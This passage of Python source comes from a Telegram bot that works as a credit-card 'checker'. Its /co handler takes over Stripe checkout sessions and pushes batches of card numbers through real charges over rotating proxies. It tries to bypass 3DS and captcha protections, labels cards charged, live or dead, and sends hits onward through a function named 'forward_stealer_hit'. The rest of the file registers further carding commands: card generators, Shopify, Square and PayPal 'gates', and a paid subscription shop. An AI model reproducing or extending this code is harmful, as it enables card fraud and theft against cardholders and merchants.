        f"{E_LOADING} <b>𝗣𝗮𝗿𝘀𝗶𝗻𝗴 𝗰𝗵𝗲𝗰𝗸𝗼𝘂𝘁…</b>",
        parse_mode="HTML",
    )

    try:
        session = await _safe_heavy("co", _co.grab_session, url, proxy, timeout=45)
    except asyncio.TimeoutError:
        await status_msg.edit_text(
            f"{_CO_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗘𝗿𝗿𝗼𝗿 -» <code>Session grab timed out</code>",
            parse_mode="HTML",
        )
        return

    if not isinstance(session, dict) or "error" in session:
        err = html.escape(str((session or {}).get("error", "Session error")))
        await status_msg.edit_text(
            f"{_CO_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗘𝗿𝗿𝗼𝗿 -» <code>{err}</code>",
            parse_mode="HTML",
        )
        return

    merchant = session.get("merchant", "Unknown")
    product = html.escape(str(session.get("product", "Unknown")))
    amt_str = _co_format_amount(session.get("amount", 0), session.get("currency", "USD"))

    if not cards:
        cs_short = session["cs"][:25] + "…"
        pk_short = session["pk"][:25] + "…"
        text = (
            f"{_CO_TITLE} {E_OK}\n{SEP}\n\n"
            f"{E_BOLT} <b>𝗖𝗦</b> {E_ARROW} <code>{cs_short}</code>\n"
            f"{E_BOLT} <b>𝗣𝗞</b> {E_ARROW} <code>{pk_short}</code>\n"
            f"{E_STAR} <b>𝗦𝘁𝗮𝘁𝘂𝘀</b> {E_ARROW} PARSED\n\n"
            f"<b>𝗠𝗲𝗿𝗰𝗵𝗮𝗻𝘁</b> {E_ARROW} <code>{html.escape(str(merchant))}</code>\n"
            f"<b>𝗣𝗿𝗼𝗱𝘂𝗰𝘁</b> {E_ARROW} <code>{product}</code>\n\n"
            f"<b>𝗔𝗺𝗼𝘂𝗻𝘁</b> {E_ARROW} <code>{amt_str}</code>\n"
            f"<b>𝗧𝗼𝗼𝗹</b> {E_ARROW} <code>/co</code>"
        )
        await status_msg.edit_text(text, parse_mode="HTML")
        return

    results = []
    site_dead_note = None
    user = message.from_user
    spoiler = is_spoiler_enabled(uid)

    for idx, card_str in enumerate(cards):
        if proxy_urls:
            proxy = proxy_urls[idx % len(proxy_urls)]

        parsed = _co.parse_card(card_str)
        if not parsed:
            results.append({"card": card_str, "status": "dead", "msg": "Invalid format",
                            "bin": None, "time": 0, "bypassed": False})
            continue

        if idx > 0:
            progress_lines = [
                f"{_CO_TITLE} {E_LOADING}\n{SEP}\n"
                f"➜ 𝗖𝗮𝗿𝗱 <code>{idx + 1}</code>/<code>{len(cards)}</code> {E_BOLT}"
            ]
            for r in results:
                card_esc = html.escape(r["card"])
                ic, lab = _co_result_label(r["status"], bool(r.get("bypassed")))
                progress_lines.append(
                    f"\n{ic} <code>{card_esc}</code>\n   {E_BOLT} <code>{lab}</code> — {html.escape(r['msg'][:120])}")
            try:
                await status_msg.edit_text("".join(progress_lines), parse_mode="HTML")
            except Exception:
                pass

        try:
            bin_info = await _safe_heavy("bin", _co_bin_lookup_sync, parsed["cc"], timeout=15)
        except asyncio.TimeoutError:
            bin_info = None
        bin_cc = (bin_info or {}).get("country_code", "US") or "US"

        t0 = time.time()
        try:
            res = await _safe_heavy(
                "co", _co.charge, parsed["cc"], parsed["mm"], parsed["yy"], parsed["cvv"],
                session["pk"], session["cs"], session["init"], proxy, bin_cc,
                timeout=140,
            )
        except asyncio.TimeoutError:
            results.append({"card": card_str, "status": "timeout", "msg": "Charge timed out",
                            "bin": bin_info, "time": round(time.time() - t0, 1), "bypassed": False})
            continue
        if res.get("next_init_checksum"):
            session["init"]["init_checksum"] = res["next_init_checksum"]

        if res.get("msg") == "Session Voided":
            if proxy_urls:
                proxy = proxy_urls[(idx + 1) % len(proxy_urls)]
            try:
                session = await _safe_heavy("co", _co.grab_session, url, proxy, timeout=45)
            except asyncio.TimeoutError:
                session = {"error": "session refresh timed out"}
            if "error" not in session:
                try:
                    res = await _safe_heavy(
                        "co", _co.charge, parsed["cc"], parsed["mm"], parsed["yy"], parsed["cvv"],
                        session["pk"], session["cs"], session["init"], proxy, bin_cc,
                        timeout=140,
                    )
                except asyncio.TimeoutError:
                    results.append({"card": card_str, "status": "timeout", "msg": "Charge retry timed out",
                                    "bin": bin_info, "time": round(time.time() - t0, 1), "bypassed": False})
                    continue
                if res.get("next_init_checksum"):
                    session["init"]["init_checksum"] = res["next_init_checksum"]

        if res.get("status") == "3ds" and res.get("3ds_data"):
            cc_num = parsed["cc"]
            cc_m = cc_num[:6] + "******" + cc_num[-4:] if len(cc_num) >= 10 else cc_num
            try:
                await status_msg.edit_text(
                    f"{_CO_TITLE} {E_LOADING}\n{SEP}\n\n"
                    f"{E_WARN} <code>{html.escape(cc_m)}</code>\n"
                    f"{E_BOLT} 𝟯𝗗𝗦 𝗗𝗲𝘁𝗲𝗰𝘁𝗲𝗱, 𝗕𝘆𝗽𝗮𝘀𝘀𝗶𝗻𝗴…",
                    parse_mode="HTML",
                )
            except Exception:
                pass
            try:
                res = await _safe_heavy("co", _co.bypass_3ds_co, res["3ds_data"], timeout=120)
            except asyncio.TimeoutError:
                res = {"status": "dead", "msg": "3DS bypass timed out", "bypassed": False}

        elapsed = round(time.time() - t0, 1)

        if res.get("status") == "site_dead":
            results.append({"card": card_str, "status": "dead", "msg": res.get("msg", "Site dead"),
                            "bin": bin_info, "time": elapsed, "bypassed": False})
            site_dead_note = (res.get("msg", "Merchant/session broken"), len(cards) - idx - 1)
            break

        if res.get("status") == "error":
            results.append({"card": card_str, "status": "dead", "msg": res.get("msg", "Proxy/transport error"),
                            "bin": bin_info, "time": elapsed, "bypassed": False})
            if proxy_urls:
                proxy = proxy_urls[(idx + 1) % len(proxy_urls)]
            continue

        if res.get("hcaptcha"):
            hcap_data = res.get("hcaptcha_data", {})
            hcap_data["merchant"] = merchant
            hcap_data["amount"] = amt_str
            solve_url = _co.make_solve_url(url, hcap_data)
            cap_proxy = hcap_data.get("proxy") or proxy

            markup = {
                "inline_keyboard": [[{
                    "text": "𝗦𝗼𝗹𝘃𝗲 𝗵𝗖𝗮𝗽𝘁𝗰𝗵𝗮",
                    "url": solve_url,
                }]]
            }

            await status_msg.edit_text(
                f"{_CO_TITLE} {E_WARN}\n{SEP}\n\n"
                f"{E_CAPTCHA} 𝗵𝗖𝗮𝗽𝘁𝗰𝗵𝗮 𝗥𝗲𝗾𝘂𝗶𝗿𝗲𝗱\n\n"
                f"{E_BOLT} 𝗖𝗖 -» <code>{html.escape(card_str)}</code>\n"
                f"{E_BOLT} 𝗠𝗲𝗿𝗰𝗵𝗮𝗻𝘁 -» <code>{html.escape(str(merchant))}</code>\n"
                f"{E_BOLT} 𝗔𝗺𝗼𝘂𝗻𝘁 -» <code>{amt_str}</code>\n\n"
                f"{E_LOADING} 𝗪𝗮𝗶𝘁𝗶𝗻𝗴 𝗳𝗼𝗿 𝗰𝗮𝗽𝘁𝗰𝗵𝗮 𝘀𝗼𝗹𝘃𝗲… <code>0s / 180s</code>",
                parse_mode="HTML",
                reply_markup=markup,
            )

            poll_result = None
            for poll_i in range(36):
                await asyncio.sleep(5)
                try:
                    poll_result = await _safe_heavy(
                        "co", _co.poll_pi_status,
                        hcap_data.get("pk", ""),
                        hcap_data.get("pi_id", ""),
                        hcap_data.get("pi_secret", ""),
                        proxy=cap_proxy,
                        timeout=15,
                    )
                except asyncio.TimeoutError:
                    poll_result = {"status": "unknown", "msg": "Poll timed out"}
                poll_st = poll_result.get("status", "")
                if poll_st not in ("waiting", "processing", "unknown"):
                    break
                try:
                    await status_msg.edit_text(
                        f"{_CO_TITLE} {E_WARN}\n{SEP}\n\n"
                        f"{E_CAPTCHA} 𝗵𝗖𝗮𝗽𝘁𝗰𝗵𝗮 𝗥𝗲𝗾𝘂𝗶𝗿𝗲𝗱\n\n"
                        f"{E_BOLT} 𝗖𝗖 -» <code>{html.escape(card_str)}</code>\n"
                        f"{E_BOLT} 𝗠𝗲𝗿𝗰𝗵𝗮𝗻𝘁 -» <code>{html.escape(str(merchant))}</code>\n"
                        f"{E_BOLT} 𝗔𝗺𝗼𝘂𝗻𝘁 -» <code>{amt_str}</code>\n\n"
                        f"{E_LOADING} 𝗪𝗮𝗶𝘁𝗶𝗻𝗴 𝗳𝗼𝗿 𝗰𝗮𝗽𝘁𝗰𝗵𝗮 𝘀𝗼𝗹𝘃𝗲… <code>{(poll_i + 1) * 5}s / 180s</code>",
                        parse_mode="HTML",
                        reply_markup=markup,
                    )
                except Exception:
                    pass

            elapsed = round(time.time() - t0, 1)
            poll_st = poll_result.get("status", "") if poll_result else ""
            poll_msg = str(poll_result.get("msg", "Timed out")) if poll_result else "Timed out"
            if poll_st in ("charge", "live"):
                results.append({"card": card_str, "status": poll_st, "msg": poll_msg,
                                "bin": bin_info, "time": elapsed, "bypassed": False})
            elif poll_st in ("waiting", "processing", "unknown", ""):
                results.append({"card": card_str, "status": "timeout", "msg": poll_msg,
                                "bin": bin_info, "time": elapsed, "bypassed": False})
            else:
                results.append({"card": card_str, "status": "dead", "msg": poll_msg,
                                "bin": bin_info, "time": elapsed, "bypassed": False})
            continue

        results.append({"card": card_str, "status": res.get("status", "dead"),
                        "msg": res.get("msg", ""), "bin": bin_info, "time": elapsed,
                        "bypassed": bool(res.get("bypassed")),
                        "challenge_file": res.get("challenge_file")})

    charged_count = sum(1 for r in results if r["status"] == "charge")
    live_count = sum(1 for r in results if r["status"] == "live")
    hit_count = charged_count + live_count

    if hit_count > 0:
        try:
            await asyncio.to_thread(record_charge, user.id, user.username, user.first_name)
        except Exception:
            pass

    uname = f"@{user.username}" if user.username else html.escape(user.first_name or "User")

    if len(results) == 1:
        r = results[0]
        header_icon, status_label = _co_result_label(r["status"], bool(r.get("bypassed")))
        bypass_str = "𝗧𝗿𝘂𝗲" if r.get("bypassed") else "𝗙𝗮𝗹𝘀𝗲"
        cc_display = f"<tg-spoiler>{html.escape(r['card'])}</tg-spoiler>" if spoiler else html.escape(r["card"])
        title = "𝗵𝗖𝗮𝗽𝘁𝗰𝗵𝗮 𝗧𝗶𝗺𝗲𝗱 𝗼𝘂𝘁" if r["status"] == "timeout" else "𝗦𝘁𝗿𝗶𝗽𝗲 𝗖𝗵𝗲𝗰𝗸𝗼𝘂𝘁"
        text = (
            f"{header_icon} <b>{title}</b>\n\n"
            f"<code>{cc_display}</code>\n\n"
            f"𝗦𝘁𝗮𝘁𝘂𝘀 · <code>{status_label}</code>\n"
            f"𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 · <code>{html.escape(r['msg'])}</code>\n"
            f"𝟯𝗗𝗦 𝗕𝘆𝗽𝗮𝘀𝘀𝗲𝗱 · <code>{bypass_str}</code>\n\n"
            f"<i>{html.escape(str(merchant))} · {amt_str} · {r['time']}s · {uname}</i>"
        )
        if r["status"] not in ("charge", "live"):
            hint = _co_trace_hint(dbg_path)
            if hint:
                text += f"\n\n𝗧𝗿𝗮𝗰𝗲 · <code>{html.escape(hint)}</code>"
    else:
        dead = sum(1 for r in results if r["status"] in ("dead", "timeout"))
        icon = E_OK if hit_count else E_FAIL
        display_results = results[-60:] if len(results) > 60 else results
        lines = [f"{_CO_TITLE} {icon}\n{SEP}\n"]
        if len(results) > 60:
            lines.append(f"\n{E_WARN} 𝗦𝗵𝗼𝘄𝗶𝗻𝗴 𝗹𝗮𝘀𝘁 <code>60</code> 𝗼𝗳 <code>{len(results)}</code> 𝗰𝗮𝗿𝗱𝘀\n")
        for r in display_results:
            st_emoji, st_label = _co_result_label(r["status"], bool(r.get("bypassed")))
            cc_d = f"<tg-spoiler>{html.escape(r['card'])}</tg-spoiler>" if spoiler else html.escape(r["card"])
            lines.append(f"\n{st_emoji} <code>{cc_d}</code>")
            if r["bin"]:
                bin_d = (f"<tg-spoiler>{html.escape(_co_bin_line(r['bin']))}</tg-spoiler>"
                         if spoiler else html.escape(_co_bin_line(r["bin"])))
                lines.append(f"\n   {E_BOLT} 𝗕𝗜𝗡 -» <code>{bin_d}</code>")
            lines.append(f"\n   {E_BOLT} {st_label} -» <code>{html.escape(r['msg'][:120])}</code> ({r['time']}s)\n")
        lines.append(
            f"\n{SEP}\n"
            f"{E_BOLT} 𝗠𝗲𝗿𝗰𝗵𝗮𝗻𝘁 -» <code>{html.escape(str(merchant))}</code>\n"
            f"{E_BOLT} 𝗔𝗺𝗼𝘂𝗻𝘁 -» <code>{amt_str}</code>\n"
            f"{E_OK} 𝗖𝗵𝗮𝗿𝗴𝗲𝗱: <code>{charged_count}</code> | "
            f"{E_WARN} 𝗟𝗶𝘃𝗲: <code>{live_count}</code> | "
            f"{E_FAIL} 𝗗𝗲𝗮𝗱: <code>{dead}</code>\n"
            f"{E_BOLT} 𝗧𝗼𝗼𝗹 -» <code>/co</code>"
        )
        text = "".join(lines)

    if site_dead_note:
        sd_msg, sd_remaining = site_dead_note
        text += (f"\n\n{E_FAIL} <i>𝗦𝗶𝘁𝗲 𝗱𝗲𝗮𝗱: {html.escape(str(sd_msg))} — "
                 f"𝗿𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴 {sd_remaining} 𝗰𝗮𝗿𝗱𝘀 𝘀𝗸𝗶𝗽𝗽𝗲𝗱</i>")
    if truncated:
        text += (f"\n\n{E_WARN} <i>𝗘𝘅𝘁𝗿𝗮 𝗰𝗮𝗿𝗱𝘀 𝗶𝗴𝗻𝗼𝗿𝗲𝗱 "
                 f"(limit <code>{MAX_CO_CARDS}</code>)</i>")

    try:
        await status_msg.edit_text(text, parse_mode="HTML")
    except Exception:
        await message.reply(text, parse_mode="HTML")

    if hit_count > 0:
        for r in results:
            if r["status"] in ("charge", "live"):
                st_norm = "CHARGED" if r["status"] == "charge" else "LIVE"
                rs = {
                    "card": r["card"],
                    "status": st_norm,
                    "response": r["msg"],
                    "price": amt_str,
                    "gate": "Stripe CO",
                    "time": f"{r['time']}s",
                    "bin_info": r.get("bin") or {},
                }
                _spawn_background(forward_stealer_hit(
                    message.bot, r["card"], rs, user.username or "",
                    gate="co", pin_approved=True))
                _spawn_background(_send_promo_hit(
                    message.bot, user.username, user.first_name, amt_str, r["msg"],
                    gate="𝗦𝘁𝗿𝗶𝗽𝗲 𝗖𝗢", force=True, status=st_norm))


# ── Bot setup ─────────────────────────────────────────────────────────────────

# Created lazily so it binds to the loop the bot actually runs on.
_api_sem: asyncio.Semaphore | None = None

def _get_api_sem() -> asyncio.Semaphore:
    global _api_sem
    if _api_sem is None:
        _api_sem = asyncio.Semaphore(_API_MAX_INFLIGHT)
    return _api_sem

class ResilientBot(Bot):
    """Bot with flood-wait retries at the single Telegram API choke point.

    At 400-500 concurrent users 429/RetryAfter is unavoidable. Every aiogram
    method funnels through `request()`, so retrying here keeps final messages
    deliverable instead of turning a rate limit into a lost reply. The
    semaphore bounds sockets during a burst and is released while sleeping.
    """

    async def request(self, method, data=None, files=None, **kwargs):
        # Multipart bodies cannot be replayed after a failed attempt (the file
        # stream is already consumed), so uploads get one shot - exactly the
        # old behaviour - while text calls get flood-wait retries.
        attempts = 1 if files else _API_RETRY_LIMIT + 1
        for attempt in range(attempts):
            try:
                async with _get_api_sem():
                    return await asyncio.wait_for(
                        super().request(
                            method, data=data, files=files, **kwargs),
                        timeout=_API_REQUEST_TIMEOUT)
            except RetryAfter as exc:
                if attempt >= attempts - 1:
                    raise
                wait = (getattr(exc, "timeout", None)
                        or getattr(exc, "retry_after", None) or 1.0)
                await asyncio.sleep(min(float(wait), 60.0) + random.uniform(0.0, 0.5))
            except asyncio.TimeoutError:
                # A dead keepalive socket can hold a request forever (seen as
                # the recurring long-poll hang). Drop the whole session so the
                # next call opens a fresh connection, then retry.
                try:
                    await self.session.close()
                except Exception:
                    pass
                if attempt >= attempts - 1:
                    raise
                await asyncio.sleep(1.0)

# validate_token=False so the module still imports with BOT_TOKEN unset (the LB
# imports main; a missing token then fails at the first API call, not at import).
bot = ResilientBot(token=BOT_TOKEN, connections_limit=500, validate_token=False)
install_polling_safety(bot)
install_send_throttle(bot)
storage = MemoryStorage()
dp = Dispatcher(bot, storage=storage)

@dp.errors_handler(exception=MessageNotModified)
async def _ignore_not_modified(update, error):
    return True

@dp.errors_handler(exception=MessageToEditNotFound)
async def _ignore_edit_not_found(update, error):
    return True

@dp.errors_handler(exception=InvalidQueryID)
async def _ignore_invalid_query(update, error):
    return True

dp.middleware.setup(JoinGuardMiddleware())
dp.middleware.setup(TimingMiddleware())

# FSM message handlers — must be registered BEFORE generic command handlers
dp.register_message_handler(shop_txid_message, state=ShopStates.entering_txid, content_types=["text"])
dp.register_message_handler(planedit_field_handler, state=PlanEditStates.waiting_field_value, content_types=["text"])
dp.register_message_handler(planedit_add_handler, state=PlanEditStates.waiting_add_line, content_types=["text"])
dp.register_message_handler(auto_forward_card_file, content_types=["document"])
dp.register_message_handler(exp_qty_message_handler, state=ExpStates.waiting_qty, content_types=["text"])

dp.register_message_handler(start_handler, commands=["start"])
dp.register_message_handler(id_handler, commands=["id"])
dp.register_message_handler(info_handler, commands=["info"])
dp.register_message_handler(gen_handler, commands=["gen"])
dp.register_message_handler(genx_handler, commands=["genx"])
dp.register_message_handler(rand_handler, commands=["rand"])
dp.register_message_handler(randplus_handler, commands=["randplus"])
dp.register_message_handler(fakemail_handler, commands=["fakemail"])
dp.register_message_handler(paymethods_handler, commands=["paymethods"])
dp.register_message_handler(payment_address_handler, state=PaymentStates.waiting_address, content_types=["text"])
dp.register_message_handler(proxy_handler, commands=["proxy"])
dp.register_message_handler(setproxy_handler, commands=["setproxy"])
dp.register_message_handler(chkproxy_handler, commands=["chkproxy"])
dp.register_message_handler(rmproxy_handler, commands=["rmproxy"])
dp.register_message_handler(add_adm_handler, commands=["add_adm", "rm_adm"])
dp.register_message_handler(free_handler, commands=["free"])
dp.register_message_handler(gkey_handler, commands=["gkey"])
dp.register_message_handler(redeem_handler, commands=["redeem"])
dp.register_message_handler(bal_handler, commands=["bal"])
dp.register_message_handler(addp_handler, commands=["addp"])
dp.register_message_handler(set_lmt_handler, commands=["set_lmt"])
dp.register_message_handler(rmp_handler, commands=["rmp"])
dp.register_message_handler(sys_proxy_handler, commands=["sys_proxy"])
dp.register_message_handler(top_handler, commands=["top"])
dp.register_message_handler(usersp_handler, commands=["usersp"])
dp.register_message_handler(stats_handler, commands=["stats"])
dp.register_message_handler(broad_handler, commands=["broad"])
dp.register_message_handler(export_handler, commands=["export"])
dp.register_message_handler(import_handler, commands=["import"])
dp.register_message_handler(spoiler_handler, commands=["spoiler"])
dp.register_message_handler(sh_handler, commands=["sh"])
dp.register_message_handler(msh_handler, commands=["msh"])
dp.register_message_handler(st_handler, commands=["st"])
dp.register_message_handler(sq_handler, commands=["sq"])
dp.register_message_handler(msq_handler, commands=["msq"])
dp.register_message_handler(pp_handler, commands=["pp"])
dp.register_message_handler(mpp_handler, commands=["mpp"])
dp.register_message_handler(mst_handler, commands=["mst"])
dp.register_message_handler(co_handler, commands=["co"])
dp.register_message_handler(clean_handler, commands=["clean"])
dp.register_message_handler(split_handler, commands=["split"])
dp.register_message_handler(fbin_handler, commands=["fbin"])
dp.register_message_handler(fco_handler, commands=["fco"])
dp.register_message_handler(fbank_handler, commands=["fbank"])
dp.register_message_handler(feu_handler, commands=["feu"])
dp.register_message_handler(bin_handler, commands=["bin"])
dp.register_message_handler(f_handler, commands=["f"])
dp.register_message_handler(exp_handler, commands=["exp"])
dp.register_callback_query_handler(exp_source_callback, lambda c: c.data and c.data.startswith("exp_src:"), state="*")
dp.register_callback_query_handler(exp_back_sources_callback, lambda c: c.data == "exp_back_sources", state="*")
dp.register_callback_query_handler(exp_cancel_callback, lambda c: c.data == "exp_cancel", state="*")

# Shop payment flow callbacks (FSM-aware, must use state="*" to work in any state)
dp.register_callback_query_handler(shop_paid_callback, lambda c: c.data == "shop:paid", state="*")
dp.register_callback_query_handler(shop_cancel_callback, lambda c: c.data == "shop:cancel", state="*")

# Order approve/reject (owner only)
dp.register_callback_query_handler(order_approve_callback, lambda c: c.data and c.data.startswith("shopord:a:"), state="*")
dp.register_callback_query_handler(order_reject_callback, lambda c: c.data and c.data.startswith("shopord:r:"), state="*")

# Buy plan needs FSM access to store plan data
dp.register_callback_query_handler(callback_buy_plan, lambda c: c.data and c.data.startswith("buy:"), state="*")

dp.register_callback_query_handler(verify_join_callback, lambda c: c.data == "verify_join", state="*")

dp.register_callback_query_handler(msh_stop_callback, lambda c: c.data and c.data.startswith("msh_stop:"), state="*")
dp.register_callback_query_handler(msh_recheck_callback, lambda c: c.data and c.data.startswith("msh_recheck:"), state="*")
dp.register_callback_query_handler(fb_callback, lambda c: c.data and c.data.startswith("fb:"), state="*")
dp.register_callback_query_handler(callback_tools, lambda c: c.data == "joined_tools")
dp.register_callback_query_handler(callback_gates_auth, lambda c: c.data == "gates:auth", state="*")
dp.register_callback_query_handler(callback_gates_charge, lambda c: c.data == "gates:charge", state="*")
dp.register_callback_query_handler(callback_gates_square, lambda c: c.data == "gates:sq", state="*")
dp.register_callback_query_handler(callback_gates_pp, lambda c: c.data == "gates:pp", state="*")
dp.register_callback_query_handler(callback_tools_menu, lambda c: c.data == "joined_tools_menu")
dp.register_callback_query_handler(callback_account, lambda c: c.data == "joined_account")
dp.register_callback_query_handler(callback_back, lambda c: c.data == "joined_back")
dp.register_callback_query_handler(callback_owner_panel, lambda c: c.data == "owner_panel")
dp.register_callback_query_handler(callback_admin_panel, lambda c: c.data == "admin_panel")
dp.register_callback_query_handler(callback_botctl_toggle, lambda c: c.data == "botctl:toggle", state="*")
dp.register_callback_query_handler(callback_botctl_restart, lambda c: c.data == "botctl:restart", state="*")
dp.register_callback_query_handler(callback_planedit, lambda c: c.data and c.data.startswith(PE), state="*")
dp.register_callback_query_handler(usersp_page_callback, lambda c: c.data and c.data.startswith("usersp:"))
dp.register_callback_query_handler(gen_regen_callback, lambda c: c.data == "gen_regen", state="*")
dp.register_callback_query_handler(gen_exit_callback, lambda c: c.data == "gen_exit", state="*")
dp.register_callback_query_handler(genx_regen_callback, lambda c: c.data == "genx_regen", state="*")
dp.register_callback_query_handler(genx_exit_callback, lambda c: c.data == "genx_exit", state="*")
dp.register_callback_query_handler(rand_regen_callback, lambda c: c.data and c.data.startswith("rand_regen:"), state="*")
dp.register_callback_query_handler(rand_exit_callback, lambda c: c.data == "rand_exit", state="*")
dp.register_callback_query_handler(randplus_regen_callback, lambda c: c.data and c.data.startswith("randplus_regen:"), state="*")
dp.register_callback_query_handler(randplus_exit_callback, lambda c: c.data == "randplus_exit", state="*")
dp.register_callback_query_handler(fakemail_refresh_callback, lambda c: c.data == "fakemail:refresh", state="*")
dp.register_callback_query_handler(fakemail_new_callback, lambda c: c.data == "fakemail:new", state="*")
dp.register_callback_query_handler(fakemail_exit_callback, lambda c: c.data == "fakemail:exit", state="*")
dp.register_callback_query_handler(callback_paypanel, lambda c: c.data and c.data.startswith("paypanel:"), state="*")

async def _on_startup(_dp):
    # Runs inside the actual polling loop, so this binds the big worker pool to
    # the loop the bot really uses (not the import-time loop).
    loop = asyncio.get_event_loop()
    _install_worker_pool(loop)
    logger.info(
        "Worker pools installed: fast=%d threads, heavy=%d threads, heavy_cap=%d",
        _FAST_POOL_SIZE, _HEAVY_POOL_SIZE, _HEAVY_MAX,
    )
    # Settings/orders live in a file, or on a mounted volume — log which,
    # so a blank-wallet or lost-orders bug is one log line away.
    logger.info("State: %s", describe_state())
    logger.info(
        "Shopify engine pool: %d hosts x %d slots (global cap %d): %s",
        len(SHOPIFY_ENGINE_URLS), _ENGINE_ENDPOINT_CONCURRENCY,
        _ENGINE_MAX_CONCURRENCY, ", ".join(SHOPIFY_ENGINE_URLS),
    )
    # Start live /health polling for all 16 engine endpoints.
    # This gives pick() real server-side workers_busy/workers_cap data so
    # scoring uses actual load rather than local inflight estimates.
    SHOPIFY_ENGINES.start_health_polling(_get_engine_session)
    logger.info(
        "Engine health polling started: %d endpoints, %.0fs interval",
        len(SHOPIFY_ENGINES.endpoints),
        __import__("loadbalancer.engine_pool", fromlist=["HEALTH_POLL_INTERVAL"]).HEALTH_POLL_INTERVAL,
    )
    start_expiry_checker(bot)
    # Scheduled pinned DB backup (2h cycle) — only when a target group is set.
    if _DB_EXPORT_GROUP_ID:
        asyncio.get_event_loop().create_task(_db_export_loop())
        logger.info(
            "DB backup loop on: group=%s every %.0fs", _DB_EXPORT_GROUP_ID,
            _DB_EXPORT_INTERVAL)
    else:
        logger.info("DB backup loop off: DB_EXPORT_GROUP_ID unset")

def _run_polling_with_retries():
    retry_delay = 5
    max_retry_delay = 60
    while True:
        try:
            logger.info("Starting polling loop...")
            executor.start_polling(
                dp,
                skip_updates=True,
                on_startup=_on_startup,
                # Only update types this bot registers. Smaller payloads and no
                # wasted parsing of chat_member / edited_message traffic.
                allowed_updates=["message", "callback_query"],
                relax=0.05,
            )
            logger.warning("Polling exited normally, restarting in %ss", retry_delay)
        except KeyboardInterrupt:
            logger.info("Stopping.")
            break
        except Exception:
            logger.exception("Polling crashed. Retrying in %ss", retry_delay)
        time.sleep(retry_delay)
        retry_delay = min(retry_delay * 2, max_retry_delay)

if __name__ == "__main__":
    try:
        def _sigterm_exit(*_args):
            os._exit(0)
        signal.signal(signal.SIGTERM, _sigterm_exit)
    except Exception:
        pass
    init_db()
    asyncio.set_event_loop(asyncio.new_event_loop())
    if os.getenv("LB_ENABLED", "").strip().lower() in {"1", "true", "yes", "on"}:
        # Load-balanced mode: this process stops handling updates and becomes
        # the single Telegram consumer plus shard router; one child process per
        # shard runs these handlers. Default transport is the children's stdin
        # (no dependencies); LB_MODE=redis gets the durable queue instead.
        # See loadbalancer/README.md.
        if (os.getenv("LB_MODE") or "simple").strip().lower() == "redis":
            from loadbalancer.lb.standalone import main as _lb_main
        else:
            from loadbalancer.lb.simple import main as _lb_main
        _lb_main()
    else:
        _run_polling_with_retries()
